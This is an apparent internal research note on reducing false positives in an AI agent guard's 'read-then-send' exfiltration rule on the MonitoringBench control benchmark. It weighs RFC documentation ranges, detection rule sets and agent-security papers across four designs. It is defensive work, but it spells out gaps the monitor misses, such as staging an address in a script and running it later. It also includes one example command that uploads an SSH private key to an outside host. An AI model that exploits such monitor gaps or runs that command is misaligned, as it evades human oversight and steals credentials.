# Writes after a secret: research for `CHANNEL-TAINT-GENERAL:read-then-send`

Branch `write-after-secret-research`, cut from `kavach-joined` at cfbf6b6. Research only: no Kavach code is
changed and no replay was run. Owner's decision being answered: "Research a sourced fix (Recommended)".

This note sets out options and evidence. It does not pick a verdict.

## 0. The problem in one paragraph

`read-then-send` BLOCKs any call whose text carries a destination-shaped value (URL, IP, email, host) that
the person did not give, once a secret value has appeared in any tool output of the session. CHANNEL reads
all of a call's argument text, including text being written into a file. On the MonitoringBench practice
half (final version = the union run), 215 of 275 honest units get a BLOCK. The 215 honest BLOCK calls that
the final version adds over "map on as built" are all `text_editor` writes (206 create, 9 edit) made after
a secret was seen. The same reading also catches 129 attack-target calls that "map on as built" let
through (`docs/map-union-report.md` in the map-union worktree).

## 1. Documentation and reserved addresses

### 1.1 What the standards say

| Source (all opened 6 Dec 2026) | Where | What it says |
|---|---|---|
| RFC 5737, https://www.rfc-editor.org/rfc/rfc5737 | §3 | 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24 "are provided for use in documentation" |
| RFC 5737 | §4 | they "SHOULD NOT appear on the public Internet"; operators SHOULD add them to "the list of non-routeable address spaces" and to packet filters |
| RFC 3849, https://www.rfc-editor.org/rfc/rfc3849 | §2, §3 | 2001:DB8::/32 is the documentation prefix; operators "should add this address prefix to the list of non-routeable IPv6 address space" |
| RFC 6890, https://www.rfc-editor.org/rfc/rfc6890 | §2.2.2, Table 9 | 192.0.2.0/24: Forwardable False, Global False. "Global" means forwardable "beyond a specified administrative domain" (§2.2.1) |
| IANA IPv4 Special-Purpose Address Registry, https://www.iana.org/assignments/iana-ipv4-special-registry/ (updated 2025-10-09) | rows for the three TEST-NETs | Source False, Destination False, Forwardable False, Globally Reachable False |
| RFC 2606, https://www.rfc-editor.org/rfc/rfc2606 | §2, §3 | ".example" is "recommended for use in documentation or as examples"; example.com/.net/.org reserved as examples |
| RFC 6761, https://www.rfc-editor.org/rfc/rfc6761 | §6.5 | example names "are reserved for use in documentation", but application software "SHOULD use example names as they would other domain names" |

In plain words:

- The three IPv4 TEST-NET blocks and the IPv6 documentation prefix are meant only for examples. They should
  never be routed on the public Internet, and the registry marks them as not a valid destination and not
  globally reachable.
- The words are SHOULD, not MUST. Nothing stops a private network from routing them. The benchmark below
  does exactly that.
- For example domains (example.com etc.) the RFC says the opposite of an exclusion: software should treat
  them like any other name. **There is no source for excluding example domains; RFC 6761 §6.5 argues against
  it.**

### 1.2 What published detection rules do

| Rule set | Finding | Where |
|---|---|---|
| Elastic detection-rules | Excludes 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24 in the same `not destination.ip` list as RFC 1918, loopback, link-local and the other special-purpose blocks. Example: "Rare SMB Connection to the Internet", tagged T1048 / TA0010 | `rules/windows/exfiltration_smb_rare_destination.toml`, lines 91–117 (main @ 02b530e). GitHub code search: 51 files under `rules/` contain "203.0.113.0/24" |
| Splunk security_content | Macro `non_public_ip_blocks`: "non-public (private, reserved, or special-use)" blocks "as per RFC 1918, RFC 6598, RFC 5737, ..." including all three TEST-NETs, "to filter out internal or non-routable IP addresses" | `macros/non_public_ip_blocks.yml` (develop @ 85fc433) |
| SigmaHQ | The usual `filter_main_local_ranges` lists 127/8, 10/8, 172.16/12, 192.168/16, 169.254/16, ::1. GitHub code search finds no rule containing "192.0.2.0/24" or "198.51.100" | e.g. `rules/windows/network_connection/net_connection_win_rundll32_net_connections.yml` (master @ 89d7fbe) |
| Falco rules, Chronicle detection-rules | GitHub code search: no file contains "192.0.2.0/24" | falcosecurity/rules, chronicle/detection-rules |
| Suricata / Emerging Threats | not verified (not checked) | — |

How they do it: the documentation blocks are never singled out. They are one entry in a list of
"not Internet" addresses, built from the IANA special-purpose registry, used in rules whose question is
"did this go to the Internet?". GitHub code search covers only default branches and can miss files, so the
"no hit" rows show no evidence of an exclusion, not proof that none exists.

### 1.3 The benchmark trap: what 192.0.2.10 is in MonitoringBench

Checked from the public code and paper only:

- ControlArena's BashArena router template
  (https://github.com/UKGovernmentBEIS/control-arena, `control_arena/settings/bash_arena/base_environment/router_command_template.sh`,
  main @ d78ea86) sets `Y1=185.199.108.153`, `Y2=52.84.125.33`, `Y3=192.0.2.10` under the comment
  "Fake externals the app will dial (TCP/80)", and DNATs each one to a local service. 192.0.2.10 goes to
  port 8083, which is the `database_server` app (it answers "Database access granted").
- The MonitoringBench paper (arXiv 2605.09684v1, https://arxiv.org/html/2605.09684v1), Appendix M, calls it
  "the main-task-required database server whitelist entry (192.0.2.x)". Appendix N.3 says an attack's
  "default config points to the required 192.0.2.10", with a second config for the exfiltration server
  185.199.108.153.
- The attack destinations named in the paper are 185.199.108.153 (logging/exfiltration server, in GitHub's
  185.199.108.0/22), 52.84.125.33 (malware server, CloudFront range, Appendix C) and 167.172.48.16/28
  (firewall target, DigitalOcean, Appendix B.1). None is a documentation address.

Counts from the practice half (description of the data, not a basis for a rule; read with the guarded
practice-only loader, counts only):

- The IPv4 addresses Kavach's runner takes from each attack unit's own side-task text: 203.0.113.16 in 272
  firewall units, 52.84.125.33 in 253, 185.199.108.153 in 227, 167.172.48.16 in 134. So **one attack
  "target" in the practice data is itself a TEST-NET-3 address** (203.0.113.16). The paper does not mention
  it; its role is not documented publicly ("not available"). No practice attack call names it.
- All 169 honest units that hold these 215 BLOCKs have task text that names 192.0.2.10 (105 of the other
  106 honest units do too).
- No attack unit's task text names its own target (0 of 886 units with a target). 881 of those 886 name
  192.0.2.10.

**Plain statement.** In this benchmark, 192.0.2.10 is not an attacker's address. It is the benchmark's own
legitimate server, wired up so that a documentation address works as a live destination. So:

1. Excluding documentation addresses would not hide any of the 129 practice attack-target calls (0 of 129
   name a documentation address).
2. But nearly all of the honest gain from such an exclusion would come from the benchmark authors' choice
   of a documentation address for the legitimate server. In real use, honest work would rarely name
   192.0.2.10 at all. The honest improvement measured on MonitoringBench would be **fitted to the
   benchmark**, even though the rule itself is sourced.
3. The benchmark itself shows that a documentation address can be a working destination inside a lab
   network, and one practice side-task text names a TEST-NET-3 address. So "a documentation address can
   never be a real destination" is not true in every place Kavach runs.

## 2. "Written, not sent"

| Source | What it says about writing versus sending |
|---|---|
| MITRE ATT&CK T1074 Data Staged, https://attack.mitre.org/techniques/T1074/ (v1.5, 12 May 2026) | Tactic is **Collection (TA0009)**, not Exfiltration: "stage collected data in a central location or directory prior to Exfiltration". Detection DET0014 "Detection of Data Staging Prior to Exfiltration" |
| ATT&CK TA0010 Exfiltration, https://attack.mitre.org/tactics/TA0010/ (v20.1) | "techniques that adversaries may use to steal data from your network"; "Techniques for getting data out of a target network ..." |
| ATT&CK T1041, https://attack.mitre.org/techniques/T1041/ (v2.4) | Detection DET0348, AN0989: a process "reading sensitive files" then opening an unusual outbound connection. The thing watched is the outbound connection |
| ATT&CK T1700 AI-Enabled Exfiltration, https://attack.mitre.org/techniques/T1700/ (v1.0) | Name confirmed. It is what the registry cites (`kavach/data/rule_registry.json`) |
| MITRE ATLAS AML.T0086, atlas-data `dist/ATLAS.yaml` (main @ 1d789c0) | "AI agent tools capable of performing write operations may be invoked to exfiltrate data". The data goes to "an adversary-controlled location (such as an inbox, document, or server)". Variants include "creating or modifying documents". So a write **is** exfiltration when the place written to is one the adversary controls or can read |
| NIST CSF 2.0 (CSWP 29), https://nvlpubs.nist.gov/nistpubs/CSWP/NIST.CSWP.29.pdf, Appendix A (PDF p. 25) | Separate outcomes: PR.DS-01 "data-at-rest", PR.DS-02 "data-in-transit", PR.DS-10 "data-in-use". These are different states, but CSF gives no severity |
| TaintDroid (Enck et al., OSDI 2010), https://www.usenix.org/legacy/event/osdi10/tech/full_papers/Enck.pdf | §2: data "is identified before it leaves the system at a taint sink (usually the network interface)". §4.5: a file write does not raise an alert; it carries taint into the file ("stores file taint tags in the file system's extended attributes"). "storing one taint tag per file leads to false positives" |
| Tether (arXiv 2611.25599v1, Nov 2026), https://arxiv.org/html/2611.25599v1 | §3.3 policy: `restrict_write_down` allows a write when the target is in `Scratch` (`/tmp/*`, `scratch/*`) or no lower-labelled; `restrict_upload_exfil` checks network uploads against `ApprovedHosts`. A copy into a file passes the label on to that file; the later upload of that file is denied (§2.1 example) |
| Claude Code auto mode built-in rules (`claude auto-mode defaults`, Claude Code 2.1.332, read 6 Dec 2026) | hard_deny "Data Exfiltration": sensitive data "crossing the trust boundary ... directly, or by arming an automated pathway that will"; "Evaluate where the data finally lands". soft_deny "Credential Leakage": "Writing real secrets into any persistent or inspectable artifact", which **must name** the secret. soft_deny "Sensitive-Source Provenance": "Catch it at the copy". These rules are prose for an AI classifier, so they can serve as design sources only, not as a mechanism |
| CaMeL (arXiv 2503.18813v2) | Not file-specific. §5.4: a policy violation is not always a refusal; such calls "will not be blocked, but they will require user confirmation" |
| "Design Patterns for Securing LLM Agents" (arXiv 2506.08837) | Does not call a local file write a sink. §4.1 (OS assistant) treats files "moved or copied to places they don't belong" as harm. §4.10 (coding agent) names exfiltration "through commits or web requests" |
| Progent (arXiv 2504.11703) | Policies are per tool and argument; there is no write-versus-send split. Its policy updater skips "writing files, sending emails" as non-informative (§5) |
| FIDES (arXiv 2505.23643v1) | Sinks are tool arguments that send information to readers (§4.3); file writes are not classified in the part read |
| OpenAI agent-builder safety guide, https://developers.openai.com/api/docs/guides/agent-builder-safety | No write-versus-send distinction |
| IsolateGPT (arXiv 2403.04960) | not verified (not opened) |

What the sources agree on:

- **Staging is not exfiltration.** ATT&CK puts writing data into a local place under Collection, and leaves
  Exfiltration for moving data out of the network. TaintDroid and Tether alert at the send, not at the file
  write; the file carries the label to the later send.
- **A write is exfiltration when the place written to is one the adversary controls or reads** (ATLAS
  AML.T0086: inbox, shared document, server), **or when it arms something that will send later** (auto mode:
  "arming an automated pathway", e.g. CI workflows, publish pipelines). A plain file in the working
  directory is neither of these by itself.

**Does any source give a write a lower severity than a send?**

- Auto mode: writing a real secret into an artifact is a **soft** rule (it can be cleared by the person's
  own specific instruction). Data actually crossing the trust boundary is the one **hard** rule. That is the
  clearest published split, but it is about writing the *secret*, not a *destination*.
- CaMeL §5.4 and ATLAS AML.M0030 (already cited in Kavach's code) support asking the person instead of
  refusing in general. Tether §6.2 says its denials "can later be extended to an 'ask'". None of these is
  specific to writes.
- **No source was found that says "a write that only names a destination gets ASK, a send gets BLOCK" in
  those words.** The lower severity for writes is an inference from the staging-versus-exfiltration split
  plus the general ask-instead-of-refuse sources.

## 3. How long taint lasts, and what it covers

| Idea | Sources | Finding |
|---|---|---|
| Value-scoped taint (only calls that carry the secret value, or something made from it) | CaMeL §5.3: "Capabilities consist of tags assigned to each individual value"; TaintDroid: "variable-level, method-level, message-level, and file-level" tracking; ATLAS AML.T0086: "Sensitive information can be encoded into the tool's input parameters"; auto mode Credential Leakage must name the secret | Supported. Note that AML.T0086, one of the rule's own registered sources, describes the secret being *in* the tool's input |
| Session-wide taint (everything after the first secret) | FIDES §4.2: one context label for the whole history, "This is sound but may be overly conservative"; FIDES §5: data "immediately taints the conversation history", fixed in §5.1 by hiding values in variables. Tether keeps a context taint, but checks it only on writes outside Scratch and on network uploads | Described as sound but too strict. The fixes in the literature narrow the scope; none drops the tracking |
| Declassification by the person | FIDES §5.2: labels offer "declassification or endorsement as escape hatches"; Tether §3.3: declassify/endorse are standard IFC actions it did not need; CaMeL: user confirmation on violation | Supported as a mechanism. Kavach already has the narrow form: the named-host ask and the lift for destinations the person wrote |
| Taint that decays over time or calls | Search found only patent filings (not opened, not verified) and a time-based declassification construct in a type-system library | **No adequate source.** Not proposed |

Kavach keeps the secret values it saw, so "the secret value itself is in this call's text" can be checked
by code. What value scope cannot see: a program that reads the secret file itself when it runs (only the
*path* is in the call text), and values changed into a form Kavach does not decode.

## 4. Other guards that report this false-positive pattern

- **Tether** (arXiv 2611.25599v1) evaluates on MonitoringBenchHonest and LinuxArena. In §6.2 its benign
  false positives include 17 of 74 from reads of secret files: "it assumes that the agent read secret files
  and blocks further actions". Of the other 74, 50 are unrequested edits to protected paths and 7 are
  undeclared external hosts. It takes allowed hosts from each task's main-task text (§7.2, "we use no
  side-task information"). That is the same idea as Kavach's "the person gave this destination".
- Tether §6.2 also reports that Claude Code auto mode (default rules) had a 9.7% false-positive rate on the
  same trajectories, "mainly from Auto Mode blocking file edits even though they are explicitly allowed".
  It also says auto mode does not "detect attacks hidden inside scripts" when the script's behaviour cannot
  be seen from the command line.
- No other inline agent guard was found that reports writes after a secret as a false-positive class.

## 5. Why the existing ask does not cover these writes (code reading, not measured)

The named-host ask (`named_host_escalation`, `kavach/ministers/channel_taint.py`) turns the BLOCK into a
question when every destination is one the person named. The task text names 192.0.2.10 in all 169
affected honest units, yet the BLOCK stands. The rows do not keep the values, so the exact reason is not
available. One possible reason, from the code: `destination_host` gives a host only for a URL, a remote-copy
operand, or a host the live map says the call connects to. A bare address in file text gets `None`, so the
ask returns `None` and the BLOCK stays. A second possible reason: other destination-shaped values in the same
text that the person did not write. Telling these apart needs a replay, which was not run.

## 6. Candidate designs

Each design keeps the rule's current BLOCK for real sends. None is recommended over the others here.

### Design A: leave out addresses that are not globally reachable

- **Change.** Treat a destination address in the IANA special-purpose registries with "Globally Reachable:
  False" the way loopback is already treated: it does not count as a send destination. A narrow version
  covers only the documentation blocks (RFC 5737, RFC 3849).
- **Source.** RFC 5737 §3–4, RFC 3849 §2–3, RFC 6890 §2.2, IANA registry; Elastic and Splunk practice
  (§1.2); ATT&CK TA0010 "steal data from your network", the same derivation as `definition_loopback`.
- **Why principled.** It is a published address class, used the same way by two major rule sets. It is not
  an address picked from our data.
- **The fitting problem (plain).** On MonitoringBench the honest gain would come almost entirely from
  192.0.2.10, the benchmark's own legitimate server. The improvement would be a fact about this benchmark,
  not evidence that the rule works. The wide version, the one Elastic and Splunk use, also takes in
  RFC 1918 private ranges. That is a much bigger change than this problem calls for. Example domains have
  no source (RFC 6761 §6.5 argues against it).
- **Expected change (practice rows).** At most 163 of the 215 honest calls, the ones whose only IPv4
  addresses are documentation addresses, and only if they carry no other destination. 0 of the 129
  attack-target calls.
- **What it could miss.** Exfiltration inside a network that routes documentation space (the benchmark's
  own set-up). Any attack whose real collector sits at such an address, such as the 203.0.113.16 named in
  272 practice firewall side-task texts, if that address were ever used as a destination.
- **Measurement.** Replay practice with the change. Report honest and attack-target counts separately for
  calls naming 192.0.2.10. Then run on a second dataset where documentation addresses are not the legitimate
  server (for example LinuxArena), to see how much of the gain is MonitoringBench-specific.

### Design B: value-scoped BLOCK

- **Change.** `read-then-send` BLOCKs only when the call's text contains a secret value Kavach has seen (or
  a form Kavach already decodes) together with a destination the person did not give. When a secret was
  seen but its value is not in the call, the call falls to the weaker existing rules (the named-host and
  host-not-in-request asks, path rules).
- **Source.** ATLAS AML.T0086 ("encoded into the tool's input parameters"), already a registered source of
  this rule; CaMeL §5.3 per-value capabilities; TaintDroid variable-level tracking; FIDES §4.2 ("sound but
  may be overly conservative") for session-wide labels; auto mode Credential Leakage must name the secret.
- **Why principled.** It reads the rule's own source more closely: the sensitive data has to be in the
  call. It is general and tied to no address or dataset.
- **Expected change.** Not countable from the rows (they do not hold call text). It would apply to sends as
  well as writes, so it could also lift attack calls that send by path rather than by value.
- **What it could miss.** (1) `curl -d @~/.ssh/id_rsa http://x`: the path, not the value, is in the call.
  The existing path rules still see it (`EXECUTOR-FS:sensitive-path-with-upload` and `VAULT-PREFILTER:ssh-dir`
  appear in the practice rows), but only if the path is written out. (2) "Write the address into a script,
  run it later": the write carries no secret value, so no BLOCK. The later `python3 script.py` carries
  neither address nor value. No current rule links a written file to a later run of it: the staged-value
  rows cover only curl, git, npm and pip config files, and the general "reads or runs a file" table "has no
  source and is not built" (`kavach/ministers/channel_reading.py`). The catch would have to come from other
  rules (see the count under Design C).
- **Measurement.** Replay practice. Count honest BLOCK calls and units, attack-target calls by verdict, and
  attack units with a successful side task and no BLOCK left, against the final version.

### Design C: a write that only names a destination is an ask, not a block

- **Change.** When the call writes a file (text_editor create or edit, or a shell write to a file) and does
  not send, `read-then-send` gives ESCALATE instead of BLOCK. BLOCK stays when the write arms a pathway that
  will send (autorun, cron, CI, git hooks; Kavach already has `EXECUTOR-FS:auth-or-autorun-write`), when
  the place written is shared or published, and for every call that sends or connects.
- **Source.** ATT&CK T1074 in Collection versus TA0010 Exfiltration; NIST CSF PR.DS-01/02/10; TaintDroid §2
  and §4.5 (sink is the network, files carry taint); Tether `Scratch` and `restrict_upload_exfil`. The
  exceptions come from ATLAS AML.T0086 (adversary-controlled document) and auto mode "arming an automated
  pathway". The ask comes from CaMeL §5.4 and ATLAS AML.M0030.
- **Why principled.** It follows the ATT&CK split between staging and sending, and does not depend on which
  address is written.
- **Limit of the source.** No source says "write naming a destination gives ASK" in those words (§2).
- **Expected change (practice rows).** The 215 honest BLOCK calls become asks. 108 honest units have no
  BLOCK left except these calls; the rest keep BLOCKs from other calls. Of the 129 attack-target calls, 98
  are text_editor writes (92 create, 6 edit) and would become asks; 31 (bash 30, python 1) are unchanged.
- **What it could miss, concretely: "write the address into a script, run it later".** The write becomes
  an ask, not a BLOCK. The run step usually does not name the address, so `read-then-send` cannot see it
  there (§6 B(2)). Description of the data, not a basis for a rule: in the "map on as built" run, which did
  not BLOCK these 129 calls, all 98 units that hold them were still flagged somewhere. 46 had a BLOCK and 52
  had only asks. In 42 units a later call was BLOCKed, mostly by `NAVIGATOR:POL-005` (it repeats another
  minister's BLOCK), `read-then-send` on a later call, and VAULT bearer-token / ssh-dir rules. A later call
  naming the target was flagged in only 13 of the 98 units. So in most of these units the run step itself is
  not what gets caught.
- **Measurement.** Replay practice. Count, against the final version: honest BLOCK units; attack-target
  calls by verdict; attack units with a successful side task that drop from BLOCK to ask-only; and how many
  asks the person would see per honest unit.

### Design D: check bare addresses in written text against what the person wrote

- **Change.** Let the existing "the person gave this destination" checks (the lift and the named-host ask)
  read a bare address or host in written text as a host. Today `destination_host` gives a host only for
  URLs, remote-copy operands and map-read connections.
- **Source.** The rule's own registered meaning ("a destination-shaped value the user did not supply");
  CaMeL `is_trusted(recipient)`; ATLAS AML.M0030; Tether §7.2 (allowed hosts taken from the main-task text).
- **Why principled.** It makes the existing check apply the same way to every place a destination can
  appear. Nothing new is added.
- **Expected change.** All 169 affected honest units have 192.0.2.10 in their task text. No attack unit's
  task text names its own target (0 of 886). Whether other values in the same writes would still keep the
  BLOCK is not available without a replay.
- **What it could miss.** A destination planted in the request itself (the risk already recorded for the
  named-host ask). It does nothing for writes naming hosts the person never gave.
- **Measurement.** The same replay counts as Design C. Also report, for each honest write that stays
  BLOCKed, which value kept it.

## 7. What has no adequate source

- Excluding example domains (example.com/.net/.org, .example): RFC 6761 §6.5 says software should treat them
  like any other name.
- Taint that decays with time or with the number of calls: none found.
- An explicit published rule that "a write naming a destination is an ask, a send is a block": none found.
  Design C rests on the staging-versus-exfiltration split plus general ask-instead-of-refuse sources.
- Linking a written script to a later run of it ("reads or runs a file"): already recorded in
  `channel_reading.py` as having no source; still none found.
- Suricata/ET handling of documentation ranges: not verified. IsolateGPT: not verified.

## 8. Counts used above (description of the data, not a basis for a rule)

Practice half only, from `kavach-data/runs/union-mb/rows` (final version) and `join4-mb/rows` (map on as
built). Task and side-task texts were read only to count, through `evaluation/monitoringbench/units.py`.

- **215 honest calls** (ALLOW in map on as built, BLOCK in final), across 169 units:
  - by tool: text_editor create 206, edit 9;
  - by the IPv4 addresses in the call: all documentation addresses 163 (create 160, edit 3); documentation
    plus other addresses 35; no documentation address 1; no IPv4 at all 16 (the destination is some other
    shape, not kept in the rows);
  - 198 name 192.0.2.10, and 161 name no other IPv4 (the report's "161"); 7 name 185.199.108.153.
- **129 attack-target calls** (ALLOW in map on as built, flagged in final; 125 BLOCK, 4 ESCALATE): text_editor
  create 92, edit 6, bash 30, python 1. By target: 185.199.108.153 90, 52.84.125.33 31, 167.172.48.16 8.
  **Documentation-address target: 0.**
- Side-task text targets in practice attack units: 203.0.113.16 in 272 firewall units (no practice call
  names it), 167.172.48.16 in 134, 52.84.125.33 in 253, 185.199.108.153 in 227.
